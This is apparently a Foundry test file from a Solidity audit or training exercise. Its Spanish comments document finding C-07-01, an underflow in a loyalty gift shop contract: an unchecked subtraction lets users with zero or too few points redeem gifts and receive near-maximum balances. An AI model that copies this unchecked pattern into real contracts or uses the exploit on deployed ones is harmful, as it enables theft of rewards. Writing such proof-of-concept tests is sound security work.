// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/07_LoyaltyGiftShop.sol";

contract Test07_LoyaltyGiftShop is Test {
    LoyaltyGiftShop public shop;
    address public owner;
    address public user;
    address public zeroPointsUser;

    function setUp() public {
        owner          = makeAddr("owner");
        user           = makeAddr("user");
        zeroPointsUser = makeAddr("zeroPointsUser");

        vm.prank(owner);
        shop = new LoyaltyGiftShop();
    }

    /// @notice C-07-01: Un usuario con 0 puntos llama a redeemGift().
    ///         El bloque unchecked provoca underflow: puntos pasan a type(uint256).max - 99.
    ///         El usuario puede canjear regalos indefinidamente sin haberlos ganado.
    function test_underflow_redeemGift_zeroPoints() public {
        uint256 giftPrice = shop.giftPrice(); // 100 puntos
        assertEq(shop.points(zeroPointsUser), 0, "Debe comenzar con 0 puntos");

        // Llamada sin puntos — debería revertir, pero no lo hace por unchecked
        vm.prank(zeroPointsUser);
        shop.redeemGift();

        uint256 pointsAfter = shop.points(zeroPointsUser);
        uint256 expectedUnderflow = type(uint256).max - giftPrice + 1;

        emit log_named_uint("Puntos tras underflow ", pointsAfter);
        emit log_named_uint("Valor esperado (max-99)", expectedUnderflow);

        assertEq(pointsAfter, expectedUnderflow, "Underflow: puntos ahora son casi max uint256");
        assertEq(shop.redeemedGifts(zeroPointsUser), 1, "Regalo registrado sin puntos reales");

        // El atacante ahora puede canjear otro regalo (tiene ~max puntos)
        vm.prank(zeroPointsUser);
        shop.redeemGift();
        assertEq(shop.redeemedGifts(zeroPointsUser), 2, "Segundo regalo tambien canjeado gratuitamente");
    }

    /// @notice C-07-01: Usuario con puntos insuficientes (50 < 100) también sufre underflow.
    function test_underflow_redeemGift_insufficientPoints() public {
        vm.prank(owner);
        shop.grantPoints(user, 50); // Solo tiene 50, necesita 100

        vm.prank(user);
        shop.redeemGift(); // Debería fallar, pero no falla

        // Puntos = 50 - 100 con unchecked = type(uint256).max - 49
        assertGt(
            shop.points(user),
            type(uint256).max / 2,
            "Puntos explotados por underflow con saldo insuficiente"
        );
    }

    /// @notice Flujo legítimo de referencia: usuario con puntos suficientes
    function test_redeemGift_legitimateFlow() public {
        vm.prank(owner);
        shop.grantPoints(user, 200);

        vm.prank(user);
        shop.redeemGift();

        assertEq(shop.points(user), 100, "Deben quedar 100 puntos");
        assertEq(shop.redeemedGifts(user), 1);
    }
}
